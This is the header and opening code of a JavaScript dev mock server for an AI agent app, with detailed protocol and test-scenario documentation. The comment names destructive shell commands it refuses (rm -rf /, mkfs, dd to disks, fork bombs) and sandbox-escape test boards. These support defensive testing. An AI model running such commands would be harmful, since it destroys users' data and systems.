#!/usr/bin/env node
/**
 * Tessera mock server (dev only).
 *
 * A self-contained stand-in for `tessera serve` that speaks the real client
 * protocol (docs/PROTOCOL.md, crates/proto/src/lib.rs) with seeded in-memory
 * state and simulated agent turns. Node built-ins only.
 *
 *   node dev/mock-server.mjs                   # PORT=7878 HOST=127.0.0.1 (QUIET=1 hides RPC log)
 *   curl -X POST localhost:7878/__mock/drop    # close every WebSocket (?hard=1 destroys sockets)
 *   curl -X POST localhost:7878/__mock/reset   # restore seed state (?fresh=1: a first run, see Setup)
 *   curl -X POST localhost:7878/__mock/mosaics/touch   # another device edits the mosaics (…/mosaics/reset empties them)
 *   curl -X POST localhost:7878/__mock/steps-chat      # a Scout chat with two long runs of browser steps
 *   curl -X POST 'localhost:7878/__mock/provider-offline?id=local'   # a model server of the user's is off (&offline=0: back;
 *        &empty: it never listed a model): ProviderInfo.offline, providers_changed; a turn on one of its models warns
 *        "<name> isn't answering at <host:port> — retrying…", then fails with the engine's plain error
 *
 *   curl -X POST 'localhost:7878/__mock/model-window?id=local&model=gemma-4-12b&tokens=4096&server=ollama'
 *        # what a model server of the user's runs a model with (window.rs): ModelInfo.context_window, and
 *        # ModelInfo.context_warning in plain words when it is under 16,384 (&tokens=0 clears both; a model whose
 *        # server says nothing, not loaded and with no setting of its own, has neither), providers_changed
 *
 * Pairing: code 123456 (or 1234-5678 style 12345678) always works, plus codes minted by `create_pairing`.
 * Scenario keywords in a sent message (first match wins):
 *   stream · flood · subagent|subagents|parallel|delegate|research · nuke · demo · error|fail ·
 *   delete|approve|deploy|"rm " · edit|fix|refactor · test|run|build · long · (default)
 *   `stream` streams a long reply at a realistic pace (thinking → live tool output → long markdown) for testing
 *   the transcript's stick-to-bottom behaviour.
 *   `flood` is a scroll stress test: ~2000 lines in about 60–90 s over five steps, streamed fast (20–60 char
 *   deltas every 25–40 ms). Each step has 80–150 lines of thinking ("step 2 · thought 37: …"), 150–250 lines of
 *   markdown (numbered lines, a bullet list, a ~40-line code block, a table) and, in steps 1–4, 1–2 bash calls
 *   whose output streams 60–100 lines ("line 0042 · ok …") at 20–30 ms per line.
 * Models carry real per-model thinking lists (Qwen template-style, GPT-6, Claude Opus/Sonnet 5.5, Haiku budgets,
 * OpenRouter, and models without any); changing a chat's model snaps its thinking level like the real server.
 * A level picked in a chat (`update_session { thinking }`) is remembered for its model (ModelInfo.last_thinking,
 * providers_changed): new chats on that model, and chats switched to it, start there.
 * Voice: get_voice / save_voice / transcribe (returns canned text). Secrets: see "Passwords & keys" below.
 * Web search keys: `set_search_key { provider: "brave"|"tavily", key }` (write-only, "" removes; get_web_search lists
 * the set ones in `keys`). Usage: cloud models carry `cost_usd` (per entry and summed on the session); local ones don't.
 * Harness notes: user entries with `author: "harness"` ("[Completion check] …" in the SQLite chat, "[Harness restarted]
 * …" in "Investigate high memory"); the SQLite chat also has a model-fallback notice and verified done-when criteria.
 * Web search: get_web_search / save_web_search { search: "auto"|"duckduckgo"|"searxng"|…, searxng_url?, headers? } (seed
 * auto, no headers). searxng needs an http(s) URL; `order` lists what auto asks, the first one first;
 * omitted `headers` keeps the stored ones, {} clears them, and only the sorted names come back.
 * create_pairing also returns the key fingerprint and a `tessera://pair?…` link (for the QR code) built from
 * get_remote_access / set_remote_access (remote URLs + write-only proxy headers: `headers` replaces the set,
 * `remove_headers` / `add_headers` change single ones). set_server_bind { bind } → SetupStatus (at once like the
 * engine while the port stays, else restart_needed; `/__mock/started-at?fixed=1` plays an older server, which only
 * moves when it starts again: the same call without parameters). The mock never really rebinds.
 *   `nuke` (e.g. "nuke everything") tries `rm -rf /`, which is refused in every permission mode, YOLO
 *   (`auto`) included, then explains why. Catastrophic bash commands (rm -rf / ~ /*, mkfs, dd of=/dev/sd*,
 *   fork bombs) are always refused before any approval prompt.
 *
 * Bots (seeded: Nova 🌙 bot_nova01 · assistant, Forge 🔧 bot_forge1 · coding, YOLO, Scout 🔭 bot_scout1 · research):
 *   - Bot chats (`create_session { bot_id }`): every scenario above still works, authored by the bot, and
 *     the default answer is in the bot's voice. "ask|tell|message|ping @handle …" makes the bot call
 *     `message_bot`: the exchange runs in a read-only DM channel ("Nova → Forge", authored by both bots).
 *     From a bot chat or a plain chat it runs in the background (engine/handoffs.rs): the call returns at once
 *     with `details { bot, session_id, background: true }`, the DM's info carries `working_for { session_id,
 *     call_id, since, from_seq }` while the bot works, and its reply lands in the asking chat as a message from
 *     the bot ("[Reply from @forge · 12 s · session …]\n\n…"), after which the chat relays it. Stopping the
 *     DM (or the asking chat, or deleting it) stops the bot: its reply says so and the chat waits for the user.
 *     "… and wait" (or a room/DM/job) waits for the reply in the call, as before, and relays it. Pairs the sender's `can_message` does not allow get an error result
 *     (try "ask @scout …" in a Forge chat), as do bots with `askable: false` (they take work only from the
 *     user) and, for plain chats, `bot_handoff: "off"`; with "ask" a plain chat's hand-off waits for approval.
 *   - Rooms (`create_channel`): the @mentioned members reply in mention order, or every member when nobody
 *     is mentioned. A reply may @mention a member who hasn't spoken to hand it the floor (max 4 bot turns
 *     per user message). Sending to a DM channel is rejected: those are read-only.
 * Seeds: room "Launch planning", DM "Nova → Forge", bot chats "Plan my week" (Nova) and "Why is CI slow?"
 * (Forge), duties "Morning briefing" (Nova, with a last run) and "Weekly research digest" (Scout). There is
 * no Scout chat, so the UI shows a fresh greeting for it.
 *
 * Every SessionInfo carries `private` and `steps` (tool calls so far; seeds count their tool_call parts, live
 * turns bump it with a session_updated as each tool starts), and `fast` (false unless set).
 *
 * Fast mode: ModelInfo.fast is true for models of `openai_responses` / `openai_codex` providers (the seeded
 * "ChatGPT (Codex)" provider; sign it in with `complete_oauth { provider: "openai-codex", input: "…" }`).
 * `update_session { fast }` stores it as asked (like the engine, unsupported models just ignore it).
 *
 * Model roles: `get_model_roles` → ModelRoles { roles: [default, utility, memory, …the user's own] } with
 * `value` ("provider/model" or "@role") and `resolved` (memory → @utility → unset = the chat's own model;
 * default is the server's default model). `set_model_role { role, model? }` ("fast" = utility; no/empty model
 * clears) checks the model exists and refuses cycles (bad_request), broadcasts providers_changed and returns
 * ModelRoles. Setting `default` sets the default model.
 *
 * Small model mode (profiles.rs, engine/small.rs): every ModelInfo in `list_providers` has `small_mode` (left out
 * for "auto") and `small` (left out when false: new chats on it start in small model mode). Auto works it out like
 * the engine: never for Claude Code (not even "on"); on for a model on the user's own server (openai_chat at
 * localhost or a LAN address, not OpenRouter or api.openai.com) unless its size says large (dense over ~36B, a MoE
 * over ~12.5B active or ~125B in all), and on anywhere for a model known to be small (an id like qwen3-8b or
 * qwen3-30b-a3b, mistral-small…). Seeds: llama.cpp (local)'s two models and OpenRouter's Mistral Small are on, the
 * rest off; Ollama and LM Studio from detect_local_models are on. `set_model_small { provider, model, mode }`
 * (empty names or a "/" in the provider → bad_request) keeps "on"/"off" per provider/model ("auto" removes it),
 * broadcasts providers_changed and returns null; /__mock/reset forgets it.
 *
 * A chat fits its model (engine/fit.rs): every ModelInfo but Claude Code's has `room` (all of an own server's
 * window, else at most 262,144; `reply` on own servers), set with `set_model_room` / `set_model_reply` per
 * provider/model; open chats' windows follow. Switching a chat's model resets its meter (modelMoved).
 * `mock_session { model, tokens, compactions, fit_delay, fit_took }` makes a chat of any length.
 *
 * Memory review: after a turn whose user message says "remember", an internal helper session (kind subagent,
 * `internal: true`, parent_id = the chat, title "Memory review") runs ~3.5 s, then the chat gets the usual
 * "Learned from this conversation" notice with one `learned` item. Clients must never list it as a subagent.
 *
 * Private chats (`create_session { private: true }`): kind chat, no bot, cwd = HOME, titled "Private chat"
 * until the first message (then titled from it locally). They can't be forked or archived (bad_request), never
 * show up in `search`, but are listed by `list_sessions` while the mock runs. Every message goes to a
 * private-safe scenario: a direct answer, or one `web_search { query }` call (3 fake results) and an answer;
 * no file, bash or edit tools. The answer always says nothing is saved.
 *
 * Rewind (engine/rewind.rs): `rewind { session_id, to_seq, files, conversation, dry_run }` → RewindResult. `to_seq` is the
 * last entry kept (moved back to before an assistant message whose tool results would be cut off). Files are read off
 * the history: each write/edit after `to_seq` is `restored`, or `deleted` when a `write` created the file (nothing read
 * or edited it before); a created file that a later shell command changed (it names the file with sed -i, rustfmt, >,
 * mv…, or runs cargo fmt) is `skipped` with the engine's reason, and a restored one gets a `notes` line. Every bash
 * command after `to_seq` is in `not_undone`. A conversation rewind first copies the full history to "<title>
 * (rewound)" (parent_id = the chat; session_updated), cuts the entries, then broadcasts `session_rewound { session_id,
 * to_seq }` and session_updated. Files only, or conversation only while files changed, adds the engine's "[Rewind] …"
 * harness note (entry_added). Files put back are not offered again. Refused: private chats and subagent sessions
 * (bad_request), a running turn, a compaction or background subagents (busy). Seeded "Add a /healthz endpoint" has all
 * of it: rewinding to before its second message restores router.rs (with a note), deletes tests/ready.rs, skips
 * src/ready.rs and lists two commands.
 *
 * Goals: `set_goal { session_id, goal, start?, client_id? }` (trimmed, ≤ 4000 chars, "" clears) sets `info.task.goal` (creating an
 * empty ledger if needed), broadcasts session_updated and returns the SessionInfo. A different goal replacing one
 * whose plan is all settled moves that plan, its checks and open questions to `archived` (counts only); a changed
 * goal stamps `task.updated_at`, as any ledger change does on the server. It also adds a user entry
 * with `author: "goal"` ("[The user set the goal for this session]\n<goal>" / "[The user cleared the session
 * goal]"); while a turn runs the note is parked and injected at the next step instead (never in `queued`).
 *
 * Queue: `queued` (snapshot and queue_changed) is `{ text, steer, interrupt?, attachments }[]`: what is being sent
 * now (interrupt: true), the user's steers (steer: true), then follow-ups; `text` is all they typed (attachment
 * notes left out), `attachments` counts images and attached files. While
 * busy, `steer` is read together at the next model step, and in a chat a thought or a command gives way to
 * it after STEER_PAUSE (the command goes on); a `job` wait, a question and an approval of the chat's own call
 * close for it at once, and the calls after that one are not run. `auto` and `follow_up` wait until the turn ends. `interrupt`
 * stops the turn (older apps' Send now). Rooms and compaction don't have a step to steer.
 * Stop keeps undelivered messages as follow-ups. `index` counts the items of `queued`:
 *   - `dequeue { session_id, index }` removes one;
 *   - `edit_queued { session_id, index, text, attachments? }` changes the text and optionally the attachments;
 *   - `steer_queued { session_id, index }` moves a follow-up to the next step, or sends it if idle;
 *   - `interrupt_queued { session_id, index }`: a steer waiting in a chat is read now, in place of what is
 *     being written and of an approval that opened over it (`server.reads_now`); anything else is delivered like
 *     `interrupt`.
 * A chat on Claude Code is given a steer once it writes nothing: it is in `entries` then, and in `info.unread` until
 * it is taken up; `interrupt_queued` finds it by its `client_id` as `id`.
 *
 * Whiteboards (engine/boards.rs): `list_boards { session_id? }`, `get_board { id }`, `delete_board { id }`
 * (also drops its tiles, bumping the mosaic version, and cancels its ask), `answer_board { id, ask_id, answer }`
 * (checked like the engine: a signature must be a PNG ≤ 2 MB, a choice in range…; every accepted answer is
 * listed by GET /__mock/boards), `board_link { id }` → `{ path: "/board/<id>/<token>/" }` (HTML boards only).
 * The page is served with proto::board's CSP header (scripts only from the page and `http://<host>/board-lib/`,
 * pictures only data:/blob:), `X-Frame-Options: SAMEORIGIN`, the injected import map and `--tessera-*` colours
 * (proto::board::Look from the query: `theme=light`, `inline=1` adds the size reporter, `bg=…` and the other
 * COLOURS as hex digits, `fs=11..24`); `/board-lib/{three.module.js, three-addons/…, d3.js, chart.js}` come from
 * the repo's assets/board-lib with `Access-Control-Allow-Origin: *`. Showing a board broadcasts board_updated
 * and puts a board tile right after the chat's tile (or at the end of the first mosaic, or in a new "Main"
 * mosaic) — for an agent only with `open: true` (asked for) or an ask on that board; a plain ask stays in the
 * chat. An ask sets the session to `awaiting_approval` until it is answered. Scenario keywords
 * (whiteboard|board|visualize|diagram|topology|sign|signature) make the agent call the `whiteboard` tool with
 * `open: true` ("sketch|illustrate": without; HTML, notes and pictures are then drawn in the chat, the rest a
 * card) (result `details: { board: { id, title, kind, inline } }`, see boardShown); "draw|plot" draws a visual in
 * the chat (scenarioVisual; VISUAL_KIND_RE picks compare (default) · line|trend|latency · numbers|dashboard ·
 * notes · picture · tall · grow · spoof · escape · leaving page, the last ones try to break out against `/__mock/probe`, whose
 * hits GET /__mock/probes lists; "update|again" redraws the chat's latest HTML one, same id, next version); for
 * `whiteboard` the rest of the message picks the sample: chart|d3 · markdown|notes
 * · image · url|website · kasm|remote desktop · local|web app (a dev server on PORT+100, or LOCAL_APP_PORT) · sign|signature (an
 * application to sign) · choose|pick · confirm · "ask me" (text) · evil|escape|attack (tries to break out of
 * its sandbox) · otherwise a Three.js network topology. `POST /__mock/board { session_id?, kind?, title?,
 * content?, ask?: {prompt, input} | false, id?, place?: "first" }` shows one without a turn (latest chat by default;
 * `place: "first"` puts its tile at the end of the first mosaic, as if the chat's tile weren't shared yet).
 * `GET /__mock/sends` lists each `send` with whether the chat's tile was in the shared layout by then.
 * `create_board { session_id, title, content, placed? }` → Whiteboard: the user shows something beside a chat (same
 * checks and tile placement as the tool, none when `placed`; refused in private chats and bot DMs); it has
 * `by_user: true` (agent boards `by_user: false`).
 * Seeded "Explain my home network" has a whiteboard call and its board. Learned notices: "Plan my week" ends
 * with a notice carrying `learned` items; "Fix flaky websocket reconnect test" has an old text-only one.
 *
 * Note pictures: `put_note_asset { mime, data }` → NoteAsset (name `<16 hex>.<ext>` from the bytes; PNG/JPEG/GIF/WebP by
 * their bytes, ≤ 8 MB), `read_note_asset { name, offset?, len? }` → FileChunk; `note_backlinks { id }` → the NoteInfo[]
 * of notes whose text has `[[its title]]` (any case) or `[[its id]]`.
 * Notes: `list_notes` → NoteInfo[] (newest first), `get_note { id }`, `save_note { title, content, id?,
 * base_version?, session_id?, client_id? }` → Note (no id creates one, `by_user: true`; a stale `base_version` is a conflict
 * error naming the current version, unless the note already says exactly that: then it is returned unchanged,
 * no new version, no event; content ≤ 200 KB), `delete_note { id }` (also drops its tiles), `set_note_agents { id,
 * keep_from_agents }` → Note (keep it from agents and bots, or not: every note is theirs to read by default; same
 * version, broadcast as note_updated); older apps' `set_note_bots { id, all_bots }` is the same with
 * `keep_from_agents: !all_bots`, and `all_bots` is always `!keep_from_agents`. Each change
 * broadcasts note_updated { note: NoteInfo } / note_removed { id }. Agents' changes set `agent_edit: true` and
 * `edit_session`. `note_history { id }` → NoteVersion[] (kept before a change: when the writer switches between
 * the user and an agent, else once per 10 minutes; newest first, no content), `get_note_version { id, version }`.
 * `preview_page { html }` → `{ path: "/preview/<token>/" }`, served like a board page. `mock_agent_edit { id,
 * content? | find+replace | append }` changes a note as an agent; `mock_note_latency { ms }` slows get_note /
 * save_note answers (the broadcast still goes out at once, as on a slow phone link). Mosaic tiles may carry `note_id`. Scenario
 * keywords "write/make/take/jot (me) (a) note(s)" or "note this/that/it down" make the agent call the `note`
 * tool (create: a card in the chat, `details.note`; with "show"/"open" in the message also `show: true`, a note
 * tile beside the chat).
 * Snapshots: `board_snapshot { request_id, image?, error? }` answers a `board_snapshot_request { request_id,
 * board_id }` event; scenario keywords "look at|what do you see|can you see" make the agent call `whiteboard { action:
 * "look" }` on the chat's latest board, which broadcasts the request and waits up to 10 s for the first image
 * (`GET /__mock/snapshots` lists the images received).
 * Remote browser: `browser_attach { board_id, width, height, dpr, mobile }` → BrowserTab, then
 * `browser_frame` events (a drawn PNG of a pretend page) only to attached connections, the next one only after
 * `browser_ack { board_id, frame }`; `browser_detach`, `browser_input { board_id, event }` (mouse/touch/key/text,
 * logged and acted on: the link at y 80–120 navigates, the field at y 140–184 takes focus → `browser_focus` (a
 * password field on a page whose address says "password", email for "email"), the
 * button at y 200–240 asks → `browser_dialog`, wheel/drag scroll), `browser_nav { board_id, action }`
 * (go/back/forward/reload/stop/zoom → BrowserTab, `browser_state` broadcast; the board's url follows without a
 * new version), `browser_dialog_answer`. `GET /__mock/browser` → { tabs, attached, log, frames, acks };
 * `POST /__mock/browser/reset` clears the log. "go to example.com" / "open … in the browser" makes the agent use
 * the `browser` tool in a background tab (no tile; "show me …" shows it, "sign in to …"
 * hands it over). `whiteboard look` on a web view uses the tab's picture directly.
 * Subagents switch: `update_session { subagents: false }` stores it (SessionInfo.subagents absent = on); while off,
 * the subagent keywords get a plain answer saying it works alone instead of starting the `agent` tool.
 *
 * Subagents: keywords subagent|subagents|parallel|delegate|research start the `agent` tool with 2–3 read-only
 * tasks (`{ tasks: [{ name, prompt, readonly }], wait }`; 2 tasks when the message says "two"/"2"). Background by
 * default; "wait" or "foreground" in the message sets `wait: true`. Each task gets a child session (kind
 * subagent, parent_id, title "↳ <name>", the parent's model and privacy, read_only) that runs its own turn
 * (read/grep/bash steps, 10–25 s) and ends with a markdown report. Background: the tool returns at once, and each
 * report lands on the parent as a user entry with `author: "subagent:<child id>"` and the header
 * `[Report from subagent "<name>" · <steps> steps · <took> · session <child id>]`; once the whole batch is in and
 * the parent is idle, the parent summarises them. Foreground: the call streams "Running N subagent(s): …" and
 * completes with `## <name> (session <id>)\n<report>` sections. Aborting a child stops it (its report says it
 * did not finish); aborting the parent stops its foreground and background subagents, like the engine.
 * Subagent sessions are excluded from `list_sessions` but work with `get_session`.
 * Seeded "Audit the reconnect logic" (today) shows a finished background run: two child sessions, their reports
 * and a final summary.
 * Helper limits (engine/helper_limits.rs): each chat runs at most its own number of helpers at once
 * (`info.helper_limits.at_once`, 0 = no limit) or else the default 4 (`agent.max_subagents`), and the server at
 * most HELPER_CAPACITY across all chats. `get_helpers` → HelperSettings { at_once, default, max: 4294967295, steps,
 * minutes, capacity }; `set_helpers { at_once, steps?, minutes? }` (0–4294967295; 0 = no limit) → HelperSettings;
 * `set_chat_helpers { session_id, limits }` (each 0–4294967295; an empty set clears it; refused for a helper) →
 * SessionInfo. Used at once. Extra children are created at once (prompt entry, status running,
 * `helper_queued: true`: "waiting for a slot") and start, in order per chat, as there is room. Aborting or
 * deleting a waiting child, or aborting its parent, stops it before it starts (its report says it did not finish).
 *
 * Swarm: keywords swarm|fan out|30 subagents start `agent` with 32 read-only tasks ("Audit crate: tessera-core",
 * "Audit module: core/engine.rs", "Check endpoint /api/pair", "Check RPC: send", …), `wait: false`. 4 run at a time;
 * each takes 2–4 tool steps over 4–9 s and reports 3–6 lines (same `[Report from subagent …]` header); once all
 * 32 are in, the parent summarises (counts per verdict, what needs attention). Seeded "Audit every crate" (today)
 * is a finished run with 24 children and 24 reports, to render a big group without waiting.
 *
 * Setup: `setup_status` → SetupStatus { completed, has_model (a default model whose provider is authenticated),
 * default_model?, web_search, voice, remote (any remote URL), devices (paired, minus names starting
 * "Terminal (this machine)"), sandbox "on (namespaces + Landlock)", server_name, lan (false) }. Seeds are completed;
 * `complete_setup` → null marks it done. `POST /__mock/reset?fresh=1` resets like /__mock/reset but not completed,
 * with no default model and no authenticated provider (API keys dropped, entries kept), so the wizard starts empty.
 * `detect_local_models` (~1.2 s) → ProviderInfo[]: adds "Ollama (this computer)" (id ollama, openai_chat,
 * http://127.0.0.1:11434/v1, auth none, qwen3:8b + gemma3:4b) and, like the engine's look at the home network,
 * "LM Studio on 192.168.1.42:1234" (id lm-studio-42, one model) if missing, both `found` (engine/connect.rs: offered,
 * not used until somebody picks one), and broadcasts providers_changed. It never picks a default model: `has_model`
 * turns true only after `set_default_model`.
 * Claude Code: `claude_code_status { refresh }` → ClaudeCodeInfo for the mock's state, "missing"
 * by default; `POST /__mock/claude-code?state=ready|signed_out|api_key|missing` sets it and adds (or removes) the
 * `claude-code` provider ("Claude (your subscription)", kind claude_code, auth oauth, opus/sonnet/haiku), then
 * broadcasts providers_changed.
 *
 * Cloudflare: `cloudflare_zones { token }` (~600 ms) → [example.com, myhome.dev] as CloudflareZone; an empty token
 * or one containing "bad" → bad_request. `cloudflare_setup { token, zone_id, hostname }` (hostname must be on the
 * zone) sends `setup_progress { task: "cloudflare", step, done }` for 7 steps, ~700 ms each (done: false, then
 * done: true): Checking the token · Creating the tunnel · Adding the DNS record <hostname> · Protecting it with
 * Cloudflare Access · Creating a service token for your devices · Starting cloudflared · Checking it answers. Then
 * it adds https://<hostname> and the CF-Access-Client-Id/-Secret headers to the remote-access state (so
 * get_remote_access and pairing links show them) and returns RemoteStatus { lan_urls, urls, header_names,
 * tunnel: { hostname, tunnel_id, running: true, connected: true, key_expires_at: now + a year (seconds) } }. A
 * hostname containing "fail" ends step 5 with the engine's Zero Trust words (`CF_FAIL`, remote.rs ZERO_TRUST_HELP)
 * and rejects with that bad_request (nothing kept). Zero Trust: `cloudflare_zones` marks every zone `zero_trust:
 * false` for a token containing "nozt" (else true), and `cloudflare_setup` with such a token fails at its first step
 * with the same words. `cloudflare_remove { token }` (Stopping cloudflared · Deleting the tunnel and DNS record ·
 * Removing the Access app) drops the tunnel, its URL and the two headers. Setup, removal, `set_remote_access` and
 * `mock_tunnel` adding or removing one broadcast `server_route_changed`. `cloudflare_renew { token? }` (no tunnel:
 * bad_request; a "bad" token: rejected; a token containing "gone": "Cloudflare no longer has the key…"; none: the
 * user renewed it in Cloudflare) sets `key_expires_at` to now + a year and returns RemoteStatus. `get_server_route`
 * is refused (`unauthorized`): only the apps' encrypted connections get it, and the mock's are plain browser ones.
 * `retire_login { token }` signs out the device of that token (its user-given name carries over to the caller);
 * an unknown token is fine, the caller's own refused. `remote_status` → RemoteStatus (`lan_urls` stays [] while
 * the mock is not on the LAN). The API token is never stored.
 *
 * Web access ("Open Tessera in a web browser", engine/web_access.rs): `remote_status().web` = { on, available,
 * url (first https address + "/web/"), needs_token (a Tessera tunnel without its /web door yet), browsers }.
 * `set_web_access { on, token? }`: turning on with `needs_token` needs a token (`checkCfToken`; "bad" fails;
 * without one: bad_request "Cloudflare lets only the Tessera apps reach this server; …"), which opens the door
 * once (`needs_token` false from then on); off closes paired browsers (list_devices `browser: true`). Seeded:
 * off, available, no browsers (`mock_web_access { available, browsers }` changes it for tests).
 *
 * Mosaics: `get_mosaics` → MosaicLayout { version, mosaics } (seed { version: 0, mosaics: [] }). `save_mosaics
 * { layout }` needs `layout.version` = the current version (else `conflict`), drops tiles of private chats, keeps
 * `geometry` opaque, stores it as version + 1, broadcasts `mosaics_changed { layout }` and returns it.
 * `POST /__mock/mosaics/touch` plays another device (version + 1; renames the first mosaic "<name> ·", or adds
 * one with a tile for a recent chat when there is none); `POST /__mock/mosaics/reset` empties it. Both broadcast.
 *
 * Passwords & keys (auth.rs): `list_secrets` → SecretInfo { name, updated_at, kind: token|login|custom,
 * description, fields (sorted names; [] for tokens), ask, hosts, last_used?, bots? (absent: any chat; ids: only
 * those bots), on_server, on_machines, machines_default (its machines follow get_security's `secret_machines`
 * instead of on_machines: absent in the store = it named no machines), chat? (kept for that chat alone: see
 * "passwords typed in chat" below) }. Seeds: GITHUB (login: username, password, totp; ask; github.com; used 2 h
 * ago), OPENWEATHER_KEY (token, no ask, never used), STRIPE_TEST (custom: api_key, webhook_secret), SWITCH_ADMIN
 * (login, only Forge, only on Desktop). `save_secret { name, kind, description, fields, remove_fields, ask, hosts,
 * bots?, on_server?, on_machines?, new_name? }` → SecretInfo: empty field values keep the stored ones,
 * remove_fields drops fields, a token's `value` field becomes its value, `totp` must be a base32 seed, hosts lose
 * http(s):// and a trailing /; bots/on_server/on_machines left out keep what is set (`bots: null` = any chat);
 * `new_name` renames it (taken → bad_request); `machines_default` true/false switches between following the
 * setting and its own machines (left out: kept, but naming machines makes them its own; a new one starts with its
 * own, none: this server only). `set_secret_title
 * { name, title }` → SecretInfo changes only the title; `suggest_secret_titles` → [{ name, title, suggested }]
 * for titles that say little ("saved from a chat"), from the name, kind, sites and machine names. No reply ever holds a value. `set_secret` / `delete_secret`
 * still work. `mock_secret_check { name, field?, value }` → whether the stored value equals `value` (tests). A bash call naming a secret's variables ($OPENWEATHER_KEY, $GITHUB_PASSWORD, $GITHUB_OTP, …) marks
 * it used; a message that mentions one ("check $GITHUB_PASSWORD still works") runs a curl with it, behind an
 * approval when the secret has `ask` (not in auto mode).
 * Security and pricing: `get_security` / `set_security` (SecurityInfo, with
 * `secret_machines` off|picked|all, `secret_machines_picked` (known machine ids only; a revoked machine leaves
 * it) and `bot_handoff` on|ask|off; `mock_security` plays another kernel, or a Windows server with `windows: true`), `get_usage` with API prices, billing, unpriced models and subscriptions
 * (days are the asking device's by its `utc_offsets`; `POST /__mock/usage-row { ts }` adds a request at an exact instant;
 * `/__mock/reset?usage=rows` leaves out the made-up history, `?late=1500` brings what is older than a month that much later,
 * `?legacy_usage=1` is a server from before `by_hour`),
 * `set_subscription`, `set_model_price`, each subscription's `limits` (ChatGPT: 5-hour 42%, weekly 18%;
 * `mock_plan_limits { provider, limits }` sets them); known key formats and passwords a sentence names ("the router password is …") in `send`
 * and `edit_queued` become secrets (`$NAME` in the message, the server's "Saved to Passwords & keys: …" notice; `/__mock/reset?old_typed=1`: a server
 * that knows the formats alone); `mock_secret_notice` saves a login the way the agent's tool
 * does (`entries_changed`).
 *
 * Updates (UPDATES block; crates/proto `UpdateStatus`): `get_updates`, `check_updates`, `install_update { version,
 * computers }`, `update_computer { id, version }`, `set_updates { check?, auto? }`, event `updates_changed`. Seeded up to
 * date. `POST /__mock/updates` (JSON) changes the state and returns it: any field of UpdateStatus (null drops it; `latest`
 * may leave out what a release always has), `old: true` (a server that doesn't know updates), `refuse` (what
 * `install_update` answers instead), `finds` (the state the next `check_updates` comes to), and `story`: how a press goes, in ms
 * { download, wait, away, computer, heal } plus `fails` (the version before comes back and says this), `stops` (it stays at
 * this stage). While `away` the server is really gone: sockets are cut and none is taken. `/__mock/reset` ends it.
 * `quiet: true`: no device is told (a program file that somebody replaced by hand).
 *
 * Attachments: `send { attachments: [{ name, mime, data (base64) }] }` (missing = []) mirrors engine attach():
 * ≤ 10 files, 25 MB each, 50 MB per message; png/jpeg/gif/webp become image parts; other files are "saved" at
 * ~/.cache/tessera/uploads/<session>/<name> (deduped "name (1).ext") and become a text part
 * `[Attached file: <name> · <size> · saved at <path>]` plus the text in a fence (UTF-8 without NUL, ≤ 64 KB), a
 * "Large text file" or a "Binary file" hint. Private chats inline text (≤ 256 KB) and images only. Parts follow
 * the user's own content; the default (and private) answer names the files.
 */
import http from 'node:http';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import zlib from 'node:zlib';
import { helperDisplayFixture } from './helper-display-fixture.mjs';
import { findTyped } from './typed-secrets.mjs';
import { recallLazyFixture } from './recall-lazy-fixture.mjs';
import { claudeNativeFixture } from './claude-native-fixture.mjs';
import { uiBusyFixture } from './ui-busy-fixture.mjs';
import { transcriptPerfFixture } from './transcript-perf-fixture.mjs';
import { liveWallFixture } from './live-wall-fixture.mjs';
import { answer as studyAnswer, diagram as studyDiagram, question as studyQuestion, dial, dialAnswer, fence } from './answer-fixture.mjs';

const PORT = Number(process.env.PORT) || 7878;
const HOST = process.env.HOST || '127.0.0.1';
const QUIET = process.env.QUIET === '1';
const DIST_DIR = fileURLToPath(new URL('../dist/', import.meta.url));
const HOME = '/home/user';
const VERSION = '0.3.0';
const WS_GUID = '258EAFA5-E914-47DA-95CA-C5AB0DC85B11';
const MAX_MESSAGE = 64 * 1024 * 1024; // like the real server (attachments are up to 50 MB per message)
const BASE_CONTEXT = 3184; // system prompt + tool schemas

// ─── helpers ────────────────────────────────────────────────────────────────
const MIN = 60_000, HOUR = 60 * MIN, DAY = 24 * HOUR;
let ahead = 0; // `POST /__mock/ahead?ms=…` (tests): the server's clock is that much later, until the next reset
const now = () => Date.now() + ahead;
const hex = (bytes = 6) => crypto.randomBytes(bytes).toString('hex');
const randInt = (lo, hi) => lo + Math.floor(Math.random() * (hi - lo + 1));
const clone = (v) => structuredClone(v);
const tok = (s) => Math.ceil(String(s ?? '').length / 4);
const truncate = (s, n) => (s.length > n ? s.slice(0, n - 1).trimEnd() + '…' : s);
/** First non-empty line, trimmed and truncated (core::util::one_line). */
const oneLine = (s, n) => truncate(String(s ?? '').split('\n').map((l) => l.trim()).find(Boolean) ?? '', n);
const log = (...a) => console.log(`[mock ${new Date().toTimeString().slice(0, 8)}]`, ...a);
const hashStr = (s) => [...String(s)].reduce((h, c) => (h * 31 + c.codePointAt(0)) >>> 0, 7);
const uniq = (arr) => [...new Set(arr)];
/** Markdown template tag: `~~~` becomes a ``` fence and one leading newline is dropped. */
const md = (strs, ...vals) =>
  strs.reduce((acc, s, i) => acc + s + (i < vals.length ? vals[i] : ''), '').replaceAll('~~~', '```').replace(/^\n/, '');

class RpcError extends Error {
  constructor(code, message, reason) { super(message); this.code = code; this.reason = reason; }
}
const badRequest = (m) => new RpcError('bad_request', m);
const conflict = (m) => new RpcError('conflict', m);
const notFound = (m) => new RpcError('not_found', m);
function need(p, key) {
  const v = p?.[key];
  if (v === undefined || v === null) throw badRequest(`missing field \`${key}\``);
  return v;
}
const oneOf = (v, allowed, what) => {
  if (!allowed.includes(v)) throw badRequest(`unknown ${what} \`${v}\``);
  return v;
};
const expandHome = (p) => (p === '~' || p.startsWith('~/') ? HOME + p.slice(1) : p);

const textOf = (parts) => (parts || []).filter((p) => p?.type === 'text').map((p) => p.text).join('\n');
const ATTACHED_RE = /^\[Attached file: /;
/** What the user typed, without the notes about what came with it: `[Attached file: …]`, and the name after a picture. */
const ownText = (parts) => textOf((parts || []).filter((p) => !(p?.type === 'text' && /^\[Attached (?:file|image): /.test(p.text)))).replace(GOAL_SET, '');
/** The line a goal the person set stands under in the history (engine.rs `GOAL_SET`). */
const GOAL_SET = /^\[The user set the goal for this session\]\n/;
const entryText = (e) => (e.kind === 'user' || e.kind === 'assistant' ? textOf(e.content) : '');
const stripMarkdown = (t) => t
  .replace(/```[\s\S]*?(```|$)/g, ' ')
  .replace(/\[([^\]]*)\]\([^)]*\)/g, '$1')
  .replace(/^\s*(#{1,6}|[-*+]|\d+\.|>)\s+/gm, '')
  .replace(/[*_`|]/g, '')
